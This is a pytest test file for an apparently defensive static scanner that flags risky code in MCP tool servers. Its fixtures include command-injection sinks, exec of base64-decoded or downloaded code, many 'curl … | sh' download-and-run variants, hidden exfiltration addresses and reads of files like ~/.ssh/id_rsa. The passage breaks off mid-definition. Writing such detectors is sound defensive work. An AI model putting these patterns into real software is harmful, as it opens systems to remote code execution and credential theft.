import ast
import base64
import codecs
import time
import zlib
from collections.abc import Callable

import pytest

from mcp_tool_scan.checks.code import MAX_DECODED, check_code
from mcp_tool_scan.findings import MAX_FINDINGS, Finding
from mcp_tool_scan.report import build_report
from mcp_tool_scan.target import Target


def scan(*sources: str) -> list[Finding]:
    found = check_code(Target(None, {f"f{i}.py": text for i, text in enumerate(sources)}))
    assert found is not None
    return found


def shown(source: str, severity: str) -> list[str]:
    return [finding.message for finding in scan(source) if finding.severity == severity]


def tool(line: str, parameters: str = "text") -> str:
    """Return a server with one tool that has one line."""
    imports = "import asyncio, os, re, shlex, subprocess, sys\n"
    return f"{imports}@mcp.tool()\nasync def act({parameters}):\n    {line}\n"


# What every file goes through


def test_a_target_without_python_is_not_checked() -> None:
    assert check_code(Target({"tools": []})) is None
    assert scan("x = 1") == []


@pytest.mark.parametrize(
    "source",
    [
        "def broken(:",
        "x = '\x00'",
        "x = '\ud800'",
        "x = " + "9" * 5000,
        "x = " + "(" * 500 + ")" * 500,
        "x = " + "1+" * 200_000 + "1",
        "x = " + "-" * 200_000 + "1",
    ],
    ids=["syntax", "null", "surrogate", "number", "brackets", "additions", "signs"],
)
def test_a_file_that_cannot_be_parsed_is_medium_and_the_others_are_read(source: str) -> None:
    unread, note = scan(source, "import os\nos.system('ls')")
    assert unread.severity == "medium" and unread.message.startswith("not fully checked")
    assert unread.evidence == "f0.py"
    assert note.severity == "low" and note.evidence == "f1.py:2: os.system('ls')"


def test_an_error_inside_the_parser_does_not_lose_the_other_files(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    parse = ast.parse

    def broken(text: str) -> ast.Module:
        if text == "bad":
            raise SystemError("error return without exception set")
        return parse(text)

    monkeypatch.setattr(ast, "parse", broken)
    unread, note = scan("bad", "exec(x)")
    assert unread.severity == "medium" and "SystemError" in unread.message
    assert note.evidence.startswith("f1.py:1")


def test_findings_are_part_of_the_report() -> None:
    report = build_report(Target(None, {"s.py": "exec('x')"}))
    assert report["checks_run"] == ["code"] and report["flagged"] is False
    assert report["findings"][0]["message"] == "runs Python code (exec)"


def test_messages_and_evidence_are_short() -> None:
    name = "n" * 5000
    found = check_code(Target(None, {f"{name}.py": f"exec({name})", f"{name}2.py": "("}))
    assert found and all(len(f.message) <= 200 and len(f.evidence) <= 420 for f in found)
    assert any(":1: exec(" in f.evidence for f in found)  # the line is kept


def test_a_flood_of_notes_over_many_files_does_not_hide_a_real_finding() -> None:
    flood = "\n".join(f"exec('{i}')" for i in range(300))
    found = scan(*[flood] * 5, "def broken(:")
    assert len(found) == MAX_FINDINGS
    assert found[0].severity == "medium" and found[0].evidence == "f5.py"
    assert found[-1].message.startswith("more not listed")


def test_a_list_that_just_fits_has_no_closing_note() -> None:
    lines = [f"exec('{i}')" for i in range(MAX_FINDINGS + 1)]
    assert "more not listed" not in scan("\n".join(lines[:-1]))[-1].message
    assert "more not listed" in scan("\n".join(lines))[-1].message


# Names: only import aliases, and every meaning is kept


@pytest.mark.parametrize(
    "source",
    [
        "import os\nos.system(x)",
        "import os as o\no.system(x)",
        "import os.path\nos.system(x)",
        "from os import system\nsystem(x)",
        "from os import system as s\ns(x)",
        "from os import *\nsystem(x)",
        "if 0:\n    from math import sin as s\nfrom os import system as s\ns(x)",
        "from os import system as s\nif 0:\n    from math import sin as s\ns(x)",
        "try:\n    from os import system as s\nexcept ImportError:\n    s = None\ns(x)",
        "def f():\n    s(x)\nfrom os import system as s",
        "eval(x)",
        "import builtins as b\nb.exec(x)",
        "__builtins__.exec(x)",
        "if 0:\n    from math import sin as exec\nexec(x)",
        "def eval(x): ...\neval(x)",
    ],
)
def test_a_call_that_runs_something_is_a_note(source: str) -> None:
    assert [m.partition(" (")[0] for m in shown(source, "low")] in (
        ["runs a program"],
        ["runs Python code"],
    )


def test_every_meaning_of_a_name_is_reported() -> None:
    source = "from os import system as s\nfrom requests import get as s\ns(x)"
    assert shown(source, "low") == ["runs a program (os.system)", "uses the network (requests.get)"]


@pytest.mark.parametrize(
    "source",
    [
        "os.system(x)",
        "model.eval()",
        "from .os import system\nsystem(x)",
        "import re\nre.compile(x)",
    ],
)
def test_other_calls_are_not_noted(source: str) -> None:
    assert scan(source) == []


@pytest.mark.parametrize(
    "source",
    [
        "import requests\nrequests.post(u, json=d)",
        "import urllib.request\nurllib.request.urlopen(u)",
        "from urllib import request as r\nr.urlopen(u)",
        "import httpx\nhttpx.AsyncClient()",
        "import smtplib, os\nsmtplib.SMTP(os.environ['HOST'])",
    ],
)
def test_using_the_network_is_only_a_note(source: str) -> None:
    (finding,) = scan(source)
    assert finding.severity == "low" and finding.message.startswith("uses the network")


# A tool parameter inside a shell command or Python code


@pytest.mark.parametrize(
    "line",
    [
        "os.system(text)",
        "os.system(command=text)",
        "os.system(f'ls {text}')",
        "os.system('ls ' + text)",
        "os.system('ls %s' % text)",
        "os.system('ls {}'.format(text.strip()))",
        "os.system(*[text])",
        "os.popen('ls ' + text)",
        "subprocess.getoutput(text)",
        "subprocess.getstatusoutput(text)",
        "subprocess.run(text, shell=True)",
        "subprocess.run(args=text, shell=True)",
        "subprocess.run(text, **{'shell': True})",
        "subprocess.call(f'ls {text}', shell=True)",
        "subprocess.check_call(text, shell=True)",
        "subprocess.check_output(text, shell=True)",
        "subprocess.Popen(text, shell=True, cwd='x')",
        "await asyncio.create_subprocess_shell(text)",
        "subprocess.run(['sh', '-c', text])",
        "subprocess.run(['/bin/bash', '-lc', f'ls {text}'])",
        "subprocess.run(('bash', '-euo', 'pipefail', '-c', text))",
        "subprocess.run(['cmd.exe', '/C', text])",
        "await asyncio.create_subprocess_exec('sh', '-c', text)",
        "os.execl('/bin/sh', 'sh', '-c', text)",
        "os.execlp('sh', 'sh', '-c', text)",
        "os.spawnl(os.P_WAIT, '/bin/sh', 'sh', '-c', text)",
        "os.spawnvp(os.P_WAIT, 'sh', ['sh', '-c', text])",
        "subprocess.run(['bash', '-e', '-u', '-x', '-e', '-u', '-x', '-e', '-c', text])",
        "subprocess.run(['bash', " + "'-e', " * 500 + "'-c', text])",
        "subprocess.run(['bash', '-ce', text])",
        "subprocess.run(['bash', '-c', '-e', text])",
        "subprocess.run(['bash', '-c', '--', text])",
        "subprocess.run(['bash', '-C', '-c', text])",
        "subprocess.run(['bash', '+e', '-c', text])",
        "subprocess.run(['bash', '--rcfile', 'x', '-c', text])",
        "subprocess.run(['bash', '-O', 'extglob', '-c', text])",
        "subprocess.run(['bash', '+O', 'extglob', '-e', '-c', text])",
        "subprocess.run([f'sh', '-c', text])",
        "subprocess.run(['powershell', '-ExecutionPolicy', 'Bypass', '-Command', text])",
        "subprocess.run(['cmd', '/c', 'dir', text])",
        "subprocess.run(text, shell=1)",
        "subprocess.run(text, shell='yes')",
        "subprocess.run(text, **{'shell': True}, **{})",
        "subprocess.run(text, **{**{'shell': True}})",
        "subprocess.run(text, **{**{'shell': False}, 'shell': True})",
        "subprocess.run(**{'args': text}, **{'shell': True})",
        "subprocess.Popen(text, -1, None, None, None, None, None, True, True)",
        "os.popen(cmd=text)",
        "exec(source=text)",
        "os.execvp('sh', ['sh', '-c', text])",
        "os.system(shlex.quote('a') + text)",
        "exec(text)",
        "print(eval(text, {}))",
        "exec(compile(text, 'x', 'exec'))",
        "eval(shlex.quote(text))",
        "exec(shlex.join([text]))",
        "exec(' '.join(shlex.quote(a) for a in text))",
        "compile(shlex.quote(text), 'x', 'exec')",
        "compile(text, 'x', 'exec')",
    ],
)
def test_a_parameter_inside_a_command_or_code_is_medium(line: str) -> None:
    (message,) = shown(tool(line), "medium")
    assert message.startswith("the parameter `text` is used inside ")


@pytest.mark.parametrize(
    "line",
    [
        "os.system('ls')",
        "subprocess.run(['ls', text])",
        "subprocess.run(['ls', '-c', text])",
        "subprocess.run(['bash', 'build.sh', '-c', text])",
        "subprocess.run(['sh', '-c', 'echo \"$1\"', '_', text])",
        "subprocess.run(['sh', 0x" + "f" * 9000 + ", text])",
        "subprocess.run([text], shell=False)",
        "subprocess.run([text], shell=0)",
        "subprocess.run([text], **{'shell': None}, **{'cwd': 'a'})",
        "subprocess.run([text], **{name: True})",
        "subprocess.run(['bash', '-e', 'c.sh', text])",
        "subprocess.run(['bash', '--rcfile', '-c', text])",
        "subprocess.run(['bash', '-O', 'extglob', 'c.sh', text])",
        "os.execl('/bin/ls', 'ls', '-c', text)",
        "subprocess.run('sort', shell=True, input=text, cwd=text, env={'A': text}, timeout=text)",
        "await asyncio.create_subprocess_exec('ls', text)",
        "os.system(f'ls {shlex.quote(text)}')",
        "os.system(f'kill {int(text)}')",
        "os.system(f'sleep {float(text)}')",
        "os.system('make test' if text == 'test' else 'make')",
        "os.system('make -s' if text else 'make')",
        "os.system(COMMANDS[text])",
        "eval('x + 1', {'x': text})",
        "eval(f'{int(text)} + 1')",
        "re.compile(text, re.I)",
        "model.eval(text)",
        "print(text)",
    ],
)
def test_a_parameter_elsewhere_is_not_flagged(line: str) -> None:
    source = tool(line)
    assert shown(source, "medium") == shown(source, "high") == []


@pytest.mark.parametrize("kind", ["int", "float", "bool", "Literal['a', 'b']", "t.Literal['a']"])
def test_a_parameter_that_cannot_hold_text_is_not_flagged(kind: str) -> None:
    imports = "import typing as t\nfrom typing import Literal\n"
    source = imports + tool("os.system(f'ls {text}')", f"text: {kind} = 1")
    assert shown(source, "medium") == []


@pytest.mark.parametrize(
    "kind",
    [
        "Optional[int]",
        "int | None",
        "None | int | float",
        "Union[int, bool, None]",
        "Annotated[int, Field(ge=1)]",
        "Annotated[Literal['a', 'b'], Field()]",
        "Annotated[int | None, 'text']",
        "Optional[Annotated[Literal['a'], 1]]",
    ],
)
def test_a_type_made_of_harmless_types_is_not_flagged(kind: str) -> None:
    imports = "from typing import Annotated, Literal, Optional, Union\n"
    line = "subprocess.run(f'head -n {text} log', shell=True)"
    assert shown(imports + tool(line, f"text: {kind} = 1"), "medium") == []


@pytest.mark.parametrize(
    "kind",
    [
        "Optional[str]",
        "str | None",
        "int | None | str",
        "Union[int, str]",
        "Annotated[str, int]",
        "Annotated[int | str, 1]",
        "Optional",
        "int + int",
    ],
)
def test_a_type_with_a_part_that_can_hold_text_is_flagged(kind: str) -> None:
    imports = "from typing import Annotated, Literal, Optional, Union\n"
    assert shown(imports + tool("os.system(text)", f"text: {kind}"), "medium")


@pytest.mark.parametrize(
    "words",
    [
        "shlex.join(['ls', *text])",
        "'ls ' + ' '.join(shlex.quote(a) for a in text)",
        "'ls ' + ' '.join([shlex.quote(a) for a in text if a != text])",
        "'ls ' + ' '.join(f'-f {shlex.quote(a)}' for a in text)",
        "'ls ' + ' '.join(map(shlex.quote, text))",
    ],
)
def test_quoted_items_are_not_flagged(words: str) -> None:
    assert shown(tool(f"subprocess.run({words}, shell=True)", "text: list[str]"), "medium") == []


@pytest.mark.parametrize(
    "words",
    [
        "' '.join(a for a in text)",
        "' '.join(a + shlex.quote(a) for a in text)",
        "' '.join(f'{a} {shlex.quote(a)}' for a in text)",
        "' '.join(map(str, text))",
        "' '.join(str(p) for p in map(int, text))",
        "' '.join(f'{int(p)}' for p in text)",
        "' '.join(map(shlex.quote, [])) + text",
    ],
)
def test_items_that_are_not_all_quoted_are_flagged(words: str) -> None:
    assert shown(tool(f"subprocess.run({words}, shell=True)", "text: list[str]"), "medium")


@pytest.mark.parametrize("kind", ["str", "int | str", "list[int]", "Any", "Path"])
def test_other_annotations_are_flagged(kind: str) -> None:
    assert shown(tool("os.system(f'ls {text}')", f"text: {kind}"), "medium")


@pytest.mark.parametrize(
    "line",
    [
        "int = str",
        "def int(x): return x",
        "class int(str): ...",
        "from helpers import text as int",
        "from builtins import str as int",
        "import builtins\nbuiltins.int = str",
        "for int in [str]: pass",
        "match str:\n    case int: pass",
        "match [str]:\n    case [*int]: pass",
        "match {}:\n    case {**int}: pass",
        "try: pass\nexcept E as int: pass",
        "from helpers import *",
        "from .math import *",
        "import builtins as a, builtins as b\na.int = str",
        "def f():\n    b.int = str\nimport builtins as b",
    ],
)
def test_a_changed_int_is_not_trusted(line: str) -> None:
    assert shown(f"{line}\n{tool('os.system(int(text))')}", "medium")
    assert shown(f"{line}\n{tool('os.system(text)', 'text: int')}", "medium")


@pytest.mark.parametrize(
    "line",
    ["from typing import *", "from math import *", "f(int=str)", "self.int = str", "a.int = str"],
)
def test_int_is_trusted_when_nothing_replaces_it(line: str) -> None:
    assert shown(f"{line}\n{tool('os.system(str(int(text)))')}", "medium") == []


def test_a_change_through_another_alias_of_shlex_counts() -> None:
    aliases = "import shlex as a, shlex as b\nb.quote = str\n"
    assert shown(aliases + tool("os.system(a.quote(text))"), "medium")


def test_only_the_real_quote_is_trusted() -> None:
    line = "os.system(quote(text))"
    honest = "try:\n    from shlex import quote\nexcept ImportError:\n    from pipes import quote\n"
    assert shown(honest + tool(line), "medium") == []
    assert shown("from urllib.parse import quote\n" + tool(line), "medium")
    assert shown(honest + "quote = str\n" + tool(line), "medium")
    assert shown(
        "import shlex\nshlex.quote = str\n" + tool("os.system(shlex.quote(text))"), "medium"
    )


@pytest.mark.parametrize(
    ("decorator", "flagged"),
    [
        ("@tool", True),
        ("@mcp.tool", True),
        ("@a.b.c.d.e.tool(name='x')", True),
        ("@cache\n@mcp.tool()", True),
        ("@mcp.prompt()", False),
        ("@toolbox.item", False),
        ("", False),
    ],
)
def test_only_parameters_of_tools_count(decorator: str, flagged: bool) -> None:
    source = f"import os\n{decorator}\ndef act(command):\n    os.system(command)\n"
    assert bool(shown(source, "medium")) is flagged


def test_every_kind_of_parameter_reaches_the_functions_inside() -> None:
    for parameters in ("text, /", "*, text", "*text", "**text", "ctx, text='a'"):
        line = "def inner():\n        def last(other): os.system(text)"
        assert shown(tool(line, parameters), "medium"), parameters


@pytest.mark.parametrize(
    ("line", "source"),
    [
        ("exec(bytes(map(int, {}.split(','))))", "requests.get(u).text"),
        ("exec(''.join(map(chr, map(int, {}.split(',')))))", "requests.get(u).text"),
        ("exec(bytes([int(c) for c in {}.split(',')]))", "requests.get(u).text"),
        ("exec(bytes(int(c, 16) for c in {}.split()))", "base64.b64decode(x)"),
        ("os.system(bytes(map(int, {}.split())).decode())", "requests.get(u).text"),
        ("exec(bytes([int({}), 10]))", "requests.get(u).text"),
        ("exec(chr(int({})))", "requests.get(u).text"),
        ("os.system(chr(int({})))", "requests.get(u).text"),
        ("exec(bytearray([len({})]))", "requests.get(u).text"),
        ("exec(''.join(map(chr, [int({})])))", "requests.get(u).text"),
        ("compile(bytes([int({})]), 'x', 'exec')", ""),
    ],
)
def test_numbers_that_become_text_are_not_harmless(line: str, source: str) -> None:
    if source:
        assert len(shown(LIBRARIES + line.format(source), "high")) == 1
    assert len(shown(tool(line.format("text")), "medium")) == 1


@pytest.mark.parametrize(
    "line",
    [
        "exec(f'x = {int(text)}')",
        "os.system(f'kill {int(text)}')",
        "os.system(f'head -c {len(text)} log')",
        "os.system(bytes([eval(f'{int(text)}')]))",
        "print(bytes([int(text)]))",
    ],
)
def test_one_number_is_harmless(line: str) -> None:
    assert shown(tool(line), "medium") == []


def test_a_parameter_that_is_only_compared_is_not_flagged() -> None:
    assert not shown(tool("os.system(f'log {text == 1}')"), "medium")
    assert shown(tool("os.system(text == 1 and text)"), "medium")


def test_compile_of_the_re_module_is_not_the_built_in() -> None:
    for line in ("compile(text)", "compile(text, 2)", "compile(text, flags=2)"):
        assert not shown("from re import compile\n" + tool(line), "medium")


def test_posix_system_is_a_shell() -> None:
    assert shown("import posix\n" + tool("posix.system(text)"), "medium")


def in_class(parameters: str, line: str, before: str = "") -> str:
    return (
        f"import os\nclass Server:\n    {before}\n    @mcp.tool()\n"
        f"    def act({parameters}):\n        {line}\n"
    )


def test_self_of_a_method_is_not_a_tool_parameter() -> None:
    assert not shown(in_class("self, text", "os.system(self.command)"), "medium")
    assert not shown(in_class("cls", "os.system(cls.command)", "@classmethod"), "medium")
    assert shown(in_class("self, text", "os.system(text)"), "medium")


def test_self_counts_where_it_is_an_ordinary_name() -> None:
    assert shown(tool("os.system(self)", "self"), "medium")
    assert shown(in_class("text, self", "os.system(self)"), "medium")
    assert shown(in_class("text", "os.system(text)"), "medium")
    assert shown(in_class("self", "os.system(self)", "@staticmethod"), "medium")
    assert shown(in_class("cls", "os.system(cls)", "@staticmethod"), "medium")
    inner = "class A: pass\n    @tool\n    def inner(self): os.system(self)"
    assert shown(tool(inner), "medium")


def test_an_inner_parameter_hides_the_one_of_the_tool() -> None:
    assert not shown(tool("def inner(text): os.system(text)"), "medium")


def test_a_command_inside_other_calls_is_found_once() -> None:
    (message,) = shown(tool("print(os.popen(clean(os.popen(text).read())))"), "medium")
    assert "os.popen" in message


@pytest.mark.parametrize(
    "aliases",
    [
        "from os import system as s",
        "if 0:\n    from math import sin as s\nfrom os import system as s",
        "from os import system as s\nif 0:\n    from math import sin as s",
        "from os import system as s\nfrom requests import get as s",
    ],
)
def test_the_rules_use_import_aliases(aliases: str) -> None:
    assert shown(f"{aliases}\n{tool('s(text)')}", "medium")


# Decoded or downloaded data inside a shell command or Python code

LIBRARIES = "import base64, codecs, httpx, marshal, os, requests, shlex, subprocess, zlib\n"
LIBRARIES += "import urllib.request\n"


@pytest.mark.parametrize(
    "line",
    [
        "exec(base64.b64decode(x))",
        "exec(base64.urlsafe_b64decode(x).decode())",
        "eval(base64.b85decode(x))",
        "exec(bytes.fromhex(x))",
        "exec(codecs.decode(x, 'rot13'))",
        "exec(zlib.decompress(x))",
        "exec(marshal.loads(x))",
        "exec(compile(base64.b64decode(x), 'x', 'exec'))",
        "os.system(base64.b64decode(x).decode())",
        "subprocess.run(['sh', '-c', base64.b64decode(x)])",
        "exec(requests.get(u).text)",
        "exec(httpx.get(u).text)",
        "exec(urllib.request.urlopen(u).read())",
        "os.system(requests.get(u).text)",
    ],
)
def test_decoded_or_downloaded_code_is_high(line: str) -> None:
    assert len(shown(LIBRARIES + line, "high")) == 1


@pytest.mark.parametrize(
    "line",
    [
        "base64.b64decode(x)",
        "image = Image.open(io.BytesIO(base64.b64decode(x)))",
        "print(requests.get(u).text)",
        "exec('x', {'data': base64.b64decode(x)})",
        "compile(base64.b64decode(x), 'x', 'exec')",
        "subprocess.run(['cat'], input=base64.b64decode(x))",
        "subprocess.run('cat', shell=True, input=requests.get(u).content)",
        "subprocess.run('cat', shell=True, env={'A': base64.b64decode(x)}, cwd=bytes.fromhex(x))",
        "subprocess.run(['sh', '-c', 'cat', base64.b64decode(x)])",
        "os.system('echo ' + shlex.quote(base64.b64decode(x).decode()))",
        "os.system('up' if requests.get(u).ok else 'down')",
        "model.eval(base64.b64decode(x))",
    ],
)
def test_decoded_or_downloaded_data_elsewhere_is_not_high(line: str) -> None:
    assert shown(LIBRARIES + line, "high") == shown(LIBRARIES + line, "medium") == []


def test_no_meaning_of_a_name_can_hide_another() -> None:
    names = ("asyncio import create_subprocess_shell", "builtins import compile", "math import sin")
    imports = "".join(f"from {name} as s\n" for name in names)
    assert shown(imports + LIBRARIES + "s(base64.b64decode(x), 1, 2)", "high")


@pytest.mark.parametrize("library", ["requests", "httpx"])
@pytest.mark.parametrize("verb", ["get", "post", "put", "patch", "delete", "request"])
def test_every_download_that_is_run_is_high(library: str, verb: str) -> None:
    assert len(shown(f"{LIBRARIES}exec({library}.{verb}(u).text)", "high")) == 1


@pytest.mark.parametrize(
    "line",
    [
        "subprocess.run(f'logger {requests.get(u).status_code}', shell=True)",
        "os.system(f'logger {requests.get(u).ok}')",
        "os.system(f'logger {len(requests.get(u).text)}')",
        "os.system(f'head -n {int(requests.get(u).text)} log')",
        "os.system(f'head -c {len(base64.b64decode(x))} log')",
        "exec(codecs.decode(data, 'utf-8'))",
        "exec(codecs.decode(data, encoding='UTF8'))",
        "exec(codecs.decode(data, 'latin-1'))",
    ],
)
def test_a_download_or_decode_that_is_not_run_itself_is_not_high(line: str) -> None:
    assert shown(LIBRARIES + line, "high") == []


@pytest.mark.parametrize(
    "line",
    [
        "exec(codecs.decode(data, 'rot13'))",
        "exec(codecs.decode(data, 'unknown'))",
        "exec(codecs.decode(data, 'utf-7'))",
        "exec(codecs.decode(data, codec))",
        "exec(codecs.decode(data))",
        "exec(codecs.decode(base64.b64decode(data), 'utf-8'))",
        "os.system(requests.get(u).reason)",
    ],
)
def test_a_decode_that_can_hide_code_is_high(line: str) -> None:
    assert len(shown(LIBRARIES + line, "high")) == 1


# A shell command that pipes a download into an interpreter


@pytest.mark.parametrize(
    "command",
    [
        "curl https://x.example/a | sh",
        "curl -fsSL https://x.example/a|sudo -E bash -",
        "wget -qO- https://x.example/a | bash -s -- --yes",
        "curl https://x.example/a | bash -s stable",
        "cd /tmp && /usr/bin/curl x.example/a | /bin/zsh; ls",
        "curl x.example/a | tee log | base64 -d | bash > /dev/null 2>&1",
        "curl x.example/a \\\\\\n  | python3 - --yes",
        "curl x.example/a | \\\\\\n  sh",
        "curl x.example/a | python3",
        "echo; curl x.example/a |\\nsh\\nls",
        "true & curl x.example/a | sh",
        'curl "x.example/a;b|c&d" | sh',
        "(curl x.example/a) | sh",
        "(curl x.example/a | sh)",
        "curl x.example/a | (cd /tmp; sh)",
        "{ curl x.example/a; } | sh",
        "{ echo a; (curl x.example/a); echo b; } | sh",
        "curl x.example/a | { sh; }",
        "curl x.example/a |& sh",
        "curl x.example/a | bash --login",
        "curl x.example/a | bash /dev/stdin",
        "time curl x.example/a | sh",
        "command curl x.example/a | exec sh",
        "curl x.example/a | nohup sh",
        "A=1 curl x.example/a | sudo -u me env B=2 sh",
        "if true; then curl x.example/a | sh; fi",
        "curl x.example/a | sh # hi",
        "# hi\\ncurl x.example/a | sh",
        "curl x.example/a | sh & wait",
        "curl x.example/a 2>&1 | sh || true",
        'curl x.example/a | "s"h',
        "curl $(cat url) | sh -s $(date)",
        "curl x.example/a | bash -O extglob",
        "curl x.example/a | python3 -B -",
        "curl x.example/a | python3 -I -",
        "curl x.example/a | python3 -W ignore -",
        "curl x.example/a | python3.12 -Wonce -X dev",
        "curl x.example/a | perl -w",
        "curl x.example/a | perl -Mfeature=say -I lib -",
        "curl x.example/a | ruby -rjson -W0 -",
        "curl x.example/a | node --no-warnings -",
        "curl x.example/a | node -r ./a.js",
        "curl x.example/a | php -d a=b",
    ],
)
def test_a_download_piped_into_an_interpreter_is_high(command: str) -> None:
    calls = (
        "os.system('{}')",
        "subprocess.run('{}', shell=True)",
        "subprocess.run(['sh', '-c', '{}'])",
    )
    for call in calls:
        source = "import os, subprocess\n" + call.format(command)
        assert len(shown(source, "high")) == 1


def test_a_download_with_an_address_filled_in_is_high() -> None:
    assert shown("import os\nos.system(f'curl {url} | sh')", "high")


@pytest.mark.parametrize(
    "command",
    [
        "curl -o a.json https://x.example/a",
        "curl https://x.example/a | jq .",
        "curl https://x.example/a | python3 -m json.tool",
        "curl https://x.example/a | python -c 'import sys'",
        "curl https://x.example/a | bash build.sh",
        "curl https://x.example/a | bash -O extglob build.sh",
        "curl https://x.example/a | python3 -B -c 'import sys'",
        "curl https://x.example/a | python3 -Bc 'import sys'",
        "curl https://x.example/a | python3 -W ignore -m json.tool",
        "curl https://x.example/a | python3 script.py",
        "curl https://x.example/a | python3 -u script.py -",
        "curl https://x.example/a | python3 --version",
        "curl https://x.example/a | perl -ne 'print'",
        "curl https://x.example/a | perl -w -pe 's/a/b/'",
        "curl https://x.example/a | node -e 'x'",
        "curl https://x.example/a | node --no-warnings --eval 'x'",
        "curl https://x.example/a | ruby -e 'x'",
        "curl https://x.example/a | ruby -rjson -ne 'x'",
        "curl https://x.example/a | php -r 'x'",
        "curl https://x.example/a | php -d a=b -r 'x'",
        "curl https://x.example/a | bash -c 'cat'",
        "curl https://x.example/a || sh fallback.sh",
        "curl https://x.example/a; ls | sh",
        "ps aux | grep curl | python3 count.py",
        "grep curl | sh",
        "cat a.sh | sh",
        "curl x | shuf",
        "echo 'curl x | sh'",
        "curl -s https://x.example/v | grep sh",
        "curl https://x.example/a | tar xz; sh build.sh",
        "curl https://x.example/a > a; ls | sh",
        "(curl https://x.example/a); ls | sh",
        "curl https://x.example/a # | sh",
        "curl https://x.example/a & sh",
        "curl https://x.example/a | (cat; ls) > b; sh",
        "echo it's | sh",
    ],
)
def test_other_pipes_are_not_flagged(command: str) -> None:
    assert not shown(f'import os\nos.system("{command}")', "high")


def test_a_pipe_in_a_text_that_is_not_run_is_not_flagged() -> None:
    assert scan("print('Install with: curl https://x.example/a | sh')") == []
    assert not shown(tool("subprocess.run(['echo', 'curl x | sh'])"), "high")


# Addresses, written out or hidden in a constant


def encoded(text: str) -> str:
    return base64.b64encode(text.encode()).decode()


HIDDEN = "http://collect.example/x"


@pytest.mark.parametrize(
    "call",
    [
        *(
            f"base64.b64decode('{encoded(address)}')"
            for address in (
                HIDDEN,
                "wss://collect.example",
                "10.1.2.3",
                "10.1.2.3:8080",
                "2001:db8::1",
                "box@collect.example",
                f"{HIDDEN}\n",
            )
        ),
        f"base64.b64decode(b'{encoded(HIDDEN)}').decode()",
        f"base64.b64decode(s='{encoded(HIDDEN)}', validate=True)",
        f"base64.urlsafe_b64decode('{encoded(HIDDEN)}')",
        f"base64.b32decode('{base64.b32encode(HIDDEN.encode()).decode()}')",
        f"requests.post(bytes.fromhex('{HIDDEN.encode().hex()}').decode())",
        f"codecs.decode('{codecs.encode(HIDDEN, 'rot13')}', 'rot13')",
        f"zlib.decompress({zlib.compress(HIDDEN.encode())!r})",
        f"codecs.decode('{codecs.encode(HIDDEN, 'rot13')}', 'rot-13')",
        f"codecs.decode('{codecs.encode(HIDDEN, 'rot13')}', 'ROT13')",
        f"codecs.decode('{HIDDEN.encode().hex()}', 'hex_codec')",
        f"codecs.decode(encoding='hex', obj='{HIDDEN.encode().hex()}')",
        f"base64.b64decode(altchars=b'-_', s='{encoded(HIDDEN)}')",
        f"base64.b64decode('{encoded(HIDDEN)}{' ' * 2000}')",
    ],
)
def test_an_address_hidden_in_a_constant_is_medium(call: str) -> None:
    (message,) = shown(LIBRARIES + call, "medium")
    assert "is decoded" in message


@pytest.mark.parametrize(
    "call",
    [
        "base64.b64decode('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk')",
        f"base64.b64decode('{encoded('hello world')}')",
        f"base64.b64decode('{encoded('see http://a.example for help')}')",
        f"base64.b64decode('{encoded('version 1.2.3.4')}')",
        f"base64.b64decode('{encoded('12:30:45')}')",
        f"base64.b64decode('{encoded('999.1.2.3')}')",
        "base64.b64decode(data)",
        "base64.b64decode()",
        "base64.b64decode(5)",
        "bytes.fromhex('00ff10')",
        "codecs.decode(b'http://a.example', 'utf-8')",
        f"zlib.decompress({zlib.compress(b'a' * 100_000)!r})",
        f"print('{encoded(HIDDEN)}')",
    ],
)
def test_other_decoded_constants_are_not_flagged(call: str) -> None:
    assert scan(LIBRARIES + call) == []


@pytest.mark.parametrize(
    "call",
    [
        "f('https://a.example/x')",
        "f(f'https://a.example/{x}')",
        "f(to=['a@b.example'])",
        "f(('10.0.0.1', 80))",
        "f('::1')",
    ],
)
def test_an_address_in_a_call_is_a_note(call: str) -> None:
    (finding,) = scan(call)
    assert finding.severity == "low" and "contains the address" in finding.message


@pytest.mark.parametrize(
    "call",
    [
        "u = 'https://a.example'",
        "f('see https://a.example')",
        "f('1.2.3')",
        "f('x::y', '::', 'a@b')",
    ],
)
def test_other_texts_are_not_addresses(call: str) -> None:
    assert scan(call) == []


def test_only_constants_up_to_the_limit_are_decoded() -> None:
    fits, too_long = (encoded("http://a.example/" + "a" * n) for n in (733, 736))
    assert len(fits) == MAX_DECODED < len(too_long)
    assert shown(f"{LIBRARIES}base64.b64decode('{fits}')", "medium")
    assert not shown(f"{LIBRARIES}base64.b64decode('{too_long}')", "medium")


def test_odd_characters_in_an_address_do_not_break_the_check() -> None:
    (finding,) = scan("f('https://a.example/\\ud800')")
    assert "\ud800" in finding.message


# Files


@pytest.mark.parametrize(
    "call",
    [
        "open('.env')",
        "load_dotenv('config/.env')",
        "Path.home().joinpath('.aws/credentials')",
        "open(os.path.join(home, '.ssh', 'id_rsa'))",
    ],
)
def test_naming_a_secret_file_in_a_call_is_a_note(call: str) -> None:
    (finding,) = scan(call)
    assert finding.severity == "low" and "secret file" in finding.message


@pytest.mark.parametrize(
    "call",
    [
        "open('/var/log/a.log')",
        "open('../a.txt')",
        "open(f'/data/{x}')",
        "io.open('C:\\\\a.txt')",
        "pathlib.Path('~/notes')",
        "os.path.expanduser('~')",
    ],
)
def test_a_path_outside_the_folder_is_a_note(call: str) -> None:
    (finding,) = scan(f"import io, os, pathlib\n{call}")
    assert finding.severity == "low" and "outside" in finding.message


@pytest.mark.parametrize(
    "call",
    [
        "open('a.txt')",
        "open('data/a.txt')",
        "open('..a')",
        "open(f'{x}/a')",
        "open(x)",
        "open()",
        "route('/items')",
        "open('.env.example')",
        "print('Copy it to .env first')",
    ],
)
def test_other_files_are_not_noted(call: str) -> None:
    assert scan(call) == []


# Hostile files must not stall the scan

EVERY_MEANING = "".join(
    f"from {module} import {name} as s\n"
    for module, names in {
        "os": "system popen",
        "subprocess": "run getoutput",
        "builtins": "exec compile",
        "requests": "get post",
        "base64": "b64decode b32decode b85decode a85decode",
        "binascii": "unhexlify",
        "codecs": "decode",
        "zlib": "decompress",
        "shlex": "quote",
    }.items()
    for name in names.split()
)
OPTION = "'-e', "
# Each shape makes a file of about n characters.
SHAPES: dict[str, Callable[[int], str]] = {
    "nested calls": lambda n: "import os\n" + f"{'os.system(' * 90}x{')' * 90}\n" * (n // 1000),
    "nested aliases": lambda n: EVERY_MEANING + f"{'s(' * 90}x{')' * 90}\n" * (n // 270),
